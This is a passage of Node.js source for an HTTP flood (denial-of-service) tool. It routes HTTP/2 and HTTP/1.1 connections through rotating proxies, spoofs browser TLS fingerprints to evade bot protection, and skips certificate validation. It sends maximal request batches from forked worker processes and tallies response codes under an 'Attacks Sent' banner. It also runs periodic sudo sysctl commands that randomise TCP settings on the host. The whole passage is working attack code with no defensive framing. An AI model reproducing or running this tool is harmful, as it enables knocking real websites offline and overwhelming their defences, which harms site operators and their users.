                    try { netSocket.destroy(); } catch (_) {}
                    markProxyFail(proxyStr);
                    settle(null);
                    return;
                }
                connectDone = true;
                netSocket.removeListener('data', onConnectData);

                const ticketKey = proxyStr + ':' + url.hostname;
                const cachedTicket = sessionTicketCache.get(ticketKey);

                const tlsOpts = {
                    socket: netSocket,
                    ALPNProtocols: ['h2'],
                    servername: url.hostname,
                    ciphers: profile.ciphers,
                    sigalgs: profile.sigalgs,
                    ecdhCurve: profile.ecdhCurve,
                    secure: true,
                    minVersion: profile.minVersion,
                    maxVersion: profile.maxVersion,
                    rejectUnauthorized: false
                };
                if (cachedTicket) tlsOpts.session = cachedTicket;

                const tlsSocket = tls.connect(tlsOpts, () => {
                    tlsSocket.setNoDelay(true);

                    const sess = tlsSocket.getSession();
                    if (sess) sessionTicketCache.set(ticketKey, sess);

                    const alpn = tlsSocket.alpnProtocol;

                    if (alpn === 'h2') {
                        clearTimeout(timeout);
                        const entry = initH2Session(tlsSocket, netSocket, proxyStr, profile);
                        markProxyOk(proxyStr);
                        settle(entry);
                    } else {
                        clearTimeout(timeout);
                        try { tlsSocket.end(); } catch (_) {}
                        try { netSocket.destroy(); } catch (_) {}
                        markProxyFail(proxyStr);
                        settle(null);
                    }
                });

                tlsSocket.on('error', () => {
                    clearTimeout(timeout);
                    try { tlsSocket.destroy(); } catch (_) {}
                    try { netSocket.destroy(); } catch (_) {}
                    markProxyFail(proxyStr);
                    settle(null);
                });
            };

            netSocket.on('data', onConnectData);
        });
    });
}

async function openH1Persistent(proxyStr, profile) {
    return new Promise((resolve) => {
        const parts = proxyStr.split(':');
        const proxyHost = parts[0];
        const proxyPort = parts[1];
        if (!proxyPort || isNaN(proxyPort)) { resolve(null); return; }

        const backoffUntil = proxyBackoff.get(proxyStr);
        if (backoffUntil && Date.now() < backoffUntil) { resolve(null); return; }

        const netSocket = net.connect(Number(proxyPort), proxyHost);
        netSocket.setNoDelay(true);
        netSocket.setKeepAlive(true, 60000);
        netSocket.setTimeout(15000, () => netSocket.destroy());

        let settled = false;
        const settle = (v) => { if (!settled) { settled = true; resolve(v); } };

        const timeout = setTimeout(() => {
            try { netSocket.destroy(); } catch (_) {}
            settle(null);
        }, 10000);

        netSocket.once('error', () => {
            clearTimeout(timeout);
            markProxyFail(proxyStr);
            settle(null);
        });

        netSocket.once('connect', () => {
            netSocket.write('CONNECT ' + url.hostname + ':' + targetPort + ' HTTP/1.1\r\nHost: ' + url.hostname + ':' + targetPort + '\r\nProxy-Connection: Keep-Alive\r\n\r\n');

            let connectBuf = Buffer.alloc(0);
            let connectDone = false;

            const onConnectData = (chunk) => {
                if (connectDone) return;
                connectBuf = Buffer.concat([connectBuf, chunk]);
                const idx = connectBuf.indexOf('\r\n\r\n');
                if (idx === -1) return;

                if (!connectBuf.slice(0, idx).toString().includes(' 200')) {
                    clearTimeout(timeout);
                    try { netSocket.destroy(); } catch (_) {}
                    markProxyFail(proxyStr);
                    settle(null);
                    return;
                }
                connectDone = true;
                netSocket.removeListener('data', onConnectData);

                const ticketKey = proxyStr + ':' + url.hostname;
                const cachedTicket = sessionTicketCache.get(ticketKey);

                const tlsOpts = {
                    socket: netSocket,
                    ALPNProtocols: ['http/1.1'],
                    servername: url.hostname,
                    ciphers: profile.ciphers,
                    sigalgs: profile.sigalgs,
                    ecdhCurve: profile.ecdhCurve,
                    secure: true,
                    minVersion: profile.minVersion,
                    maxVersion: profile.maxVersion,
                    rejectUnauthorized: false
                };
                if (cachedTicket) tlsOpts.session = cachedTicket;

                const tlsSocket = tls.connect(tlsOpts, () => {
                    tlsSocket.setNoDelay(true);

                    const sess = tlsSocket.getSession();
                    if (sess) sessionTicketCache.set(ticketKey, sess);

                    clearTimeout(timeout);

                    const entry = {
                        tlsSocket, netSocket,
                        proxyKey: proxyStr,
                        buffer: Buffer.alloc(0),
                        jar: new Map(),
                        browserProfile: profile,
                        browserVersion: getBrowserVersionForProfile(profile.profileName),
                        requestCount: 0,
                        lastUrl: null,
                        dead: false,
                        alpnProtocol: 'http/1.1'
                    };

                    tlsSocket.on('error', () => { entry.dead = true; try { tlsSocket.destroy(); } catch (_) {} });
                    tlsSocket.on('close', () => { entry.dead = true; });
                    netSocket.on('close', () => { entry.dead = true; });

                    markProxyConnStart(proxyStr);
                    markProxyOk(proxyStr);

                    const arr = sessionPool.get(proxyStr) || [];
                    arr.push(entry);
                    sessionPool.set(proxyStr, arr);

                    settle(entry);
                });

                tlsSocket.on('error', () => {
                    clearTimeout(timeout);
                    try { tlsSocket.destroy(); } catch (_) {}
                    try { netSocket.destroy(); } catch (_) {}
                    markProxyFail(proxyStr);
                    settle(null);
                });
            };

            netSocket.on('data', onConnectData);
        });
    });
}

function sendH1Request(session) {
    return new Promise((resolve) => {
        const ctx = buildContext(session);
        const req = buildH1Request(
            session.browserProfile.profileName,
            reqmethod, url.hostname, targetPath,
            session.browserVersion, ctx
        );

        let done = false;
        const finish = () => { if (!done) { done = true; resolve(); } };
        const timeout = setTimeout(finish, 5000);

        const onData = (chunk) => {
            session.buffer = Buffer.concat([session.buffer, chunk]);
            const parsed = parseH1Response(session.buffer);
            if (!parsed) return;

            session.buffer = parsed.remaining;

            if (debugMode && parsed.status) {
                if (!statuses[parsed.status]) statuses[parsed.status] = 0;
                statuses[parsed.status]++;
            }

            for (const sc of parsed.setCookies) absorbCookie(session.jar, sc);

            session.requestCount++;
            session.lastUrl = 'https://' + url.hostname + targetPath;

            clearTimeout(timeout);
            session.tlsSocket.removeListener('data', onData);
            finish();
        };

        session.tlsSocket.on('data', onData);
        try { session.tlsSocket.write(req); } catch (_) { finish(); }
    });
}

function sendBatch(entry) {
    if (entry.dead || !entry.tlsSocket || entry.tlsSocket.destroyed) return 0;
    if (!entry.settingsReceived) return 0;

    const available = entry.remoteMaxStreams - entry.inFlight;
    if (available <= 0) return 0;

    let batchSize;
    if (isFull) {
        batchSize = Math.min(available, MAX_STREAMS_PER_SESSION, entry.remoteMaxStreams);
    } else {
        batchSize = Math.min(available, 16, entry.remoteMaxStreams);
    }
    if (batchSize <= 0) return 0;

    const ctx = buildContext(entry);
    const requests = [];

    for (let i = 0; i < batchSize; i++) {
        const streamId = entry.streamId;
        entry.streamId += 2;

        const headers = buildH2Headers(entry.browserProfile.profileName, reqmethod, url, ctx);
        const packed = entry.hpack.encode(headers);

        const endStreamOnHeaders = (reqmethod === 'GET' || reqmethod === 'HEAD');
        const flags = 0x4 | (endStreamOnHeaders ? 0x1 : 0);

        requests.push(encodeFrame(streamId, 1, packed, flags));
        entry.inFlight++;

        if (reqmethod === 'POST' && ctx.postBody) {
            requests.push(encodeFrame(streamId, 0, Buffer.from(ctx.postBody), 0x1));
        }
    }

    entry.requestCount += batchSize;
    entry.lastUrl = 'https://' + url.hostname + targetPath;

    try {
        entry.tlsSocket.write(Buffer.concat(requests), (err) => {
            if (err) cleanupSession(entry);
        });
    } catch (_) {
        cleanupSession(entry);
        return 0;
    }

    return batchSize;
}

let running = true;

async function sessionSlot(proxyStr) {
    while (running) {
        const h = ensureHealth(proxyStr);
        if (h.blacklistedUntil > Date.now()) {
            await sleep(3000);
            continue;
        }

        let useH2 = true;
        if (httpVersionMode === 1) useH2 = false;
        else if (httpVersionMode === 'mix') useH2 = Math.random() < 0.5;
        else if (!useH2Possible) useH2 = false;

        if (useH2) {
            const profile = pickJa4();
            const session = await openH2Session(proxyStr, profile);
            if (!session || session.dead) {
                await sleep(getRandomInt(100, 300));
                continue;
            }

            while (!session.dead && running) {
                if (!session.settingsReceived) {
                    await sleep(15);
                    continue;
                }
                const sent = sendBatch(session);
                if (sent === 0) {
                    await sleep(isFull ? 5 : 15);
                    continue;
                }
                if (isFull) {
                    await sleep(5);
                } else {
                    await sleep(Math.max(10, (sent * 1000) / ratelimit));
                }
            }
        } else {
            const session = await openH1Persistent(proxyStr, pickJa4());
            if (!session || session.dead) {
                await sleep(getRandomInt(100, 300));
                continue;
            }

            while (!session.dead && running) {
                await sendH1Request(session);
                await sleep(isFull ? 5 : Math.max(10, 1000 / ratelimit));
            }
        }
    }
}

function TCP_CHANGES_SERVER() {
    const congestionControlOptions = ['cubic', 'reno', 'bbr', 'dctcp', 'hybla'];
    const sackOptions = ['1', '0'];
    const windowScalingOptions = ['1', '0'];
    const timestampsOptions = ['1', '0'];
    const tcpFastOpenOptions = ['3', '2', '1', '0'];

    const congestionControl = getRandomElement(congestionControlOptions);
    const sack = getRandomElement(sackOptions);
    const windowScaling = getRandomElement(windowScalingOptions);
    const timestamps = getRandomElement(timestampsOptions);
    const tcpFastOpen = getRandomElement(tcpFastOpenOptions);

    const command = 'sudo sysctl -w net.ipv4.tcp_congestion_control=' + congestionControl +
        ' net.ipv4.tcp_sack=' + sack +
        ' net.ipv4.tcp_window_scaling=' + windowScaling +
        ' net.ipv4.tcp_timestamps=' + timestamps +
        ' net.ipv4.tcp_fastopen=' + tcpFastOpen;

    exec(command, () => {});
}

setInterval(() => { timer++; }, 1000);

setInterval(() => {
    if (timer <= 10) {
        custom_header = custom_header + 1;
        custom_window = custom_window + 1;
        custom_table = custom_table + 1;
        custom_update = custom_update + 1;
    } else {
        custom_table = 65536;
        custom_window = 6291456;
        custom_header = 262144;
        custom_update = 15663105;
        timer = 0;
    }
}, 10000);

const totalSlots = Math.min(MAX_CONNS, proxy.length * PROXY_CONN_CAP);
const slotsPerWorker = Math.max(1, Math.ceil(totalSlots / threads));

if (cluster.isMaster) {
    const workers = {};

    for (let i = 0; i < threads; i++) {
        cluster.fork({ core: i % os.cpus().length });
    }
    console.log('Attacks Sent | slots=' + totalSlots + ' | per-worker=' + slotsPerWorker + ' | proxies=' + proxy.length + ' | proxy-cap=' + PROXY_CONN_CAP + ' | batch=' + MAX_STREAMS_PER_SESSION);

    const __workerSnap = {};
    const __cum = { 200: 0, 403: 0, 429: 0, other: 0 };
    let __lastCum = { 200: 0, 403: 0, 429: 0, other: 0 };

    function __absorb() {
        for (const wid in workers) {
            const msg = workers[wid][1];
            if (!msg) continue;
            const prev = __workerSnap[wid] || {};
            for (const code in msg) {
                const d = (msg[code] || 0) - (prev[code] || 0);
                if (d > 0) {
                    if (code === '200') __cum[200] += d;
                    else if (code === '403') __cum[403] += d;
                    else if (code === '429') __cum[429] += d;
                    else __cum.other += d;
                }
            }
            __workerSnap[wid] = Object.assign({}, msg);
        }
    }

    function __printSummary() {
        __absorb();
        const d = {
            200: __cum[200] - __lastCum[200],
            403: __cum[403] - __lastCum[403],
            429: __cum[429] - __lastCum[429],
            other: __cum.other - __lastCum.other
        };
        __lastCum = Object.assign({}, __cum);
        const t = new Date().toLocaleTimeString('en-GB');
        console.log('[' + t + '] 200 ' + __cum[200] + ' (+' + d[200] + ') 403 ' + __cum[403] + ' (+' + d[403] + ') 429 ' + __cum[429] + ' (+' + d[429] + ') other ' + __cum.other + ' (+' + d.other + ')');
    }

    function __printFinal() {
        __absorb();
        const total = __cum[200] + __cum[403] + __cum[429] + __cum.other;
        console.log('\nFinal: 200=' + __cum[200] + ' 403=' + __cum[403] + ' 429=' + __cum[429] + ' other=' + __cum.other + ' total=' + total);
    }

    if (debugMode) {
        setInterval(__printSummary, 1000);
    }
    process.on('SIGINT', () => { __printFinal(); process.exit(0); });

    cluster.on('exit', (worker) => {
        delete __workerSnap[worker.id];
        delete workers[worker.id];
        cluster.fork({ core: worker.id % os.cpus().length });
    });

    cluster.on('message', (worker, message) => {
        workers[worker.id] = [worker, message];
    });

    setInterval(TCP_CHANGES_SERVER, 5000);
    setTimeout(() => { __printFinal(); process.exit(0); }, time * 1000);

} else {
    (async () => {
        for (let i = 0; i < slotsPerWorker; i++) {
            const proxyStr = proxy[i % proxy.length];
            sessionSlot(proxyStr);
            if (i % 20 === 0) await sleep(10);
        }
    })();

    if (debugMode) {
        setInterval(() => {
            try { process.send(Object.assign({}, statuses)); } catch (_) {}
        }, 250);
    }

    setTimeout(() => process.exit(0), time * 1000);
}
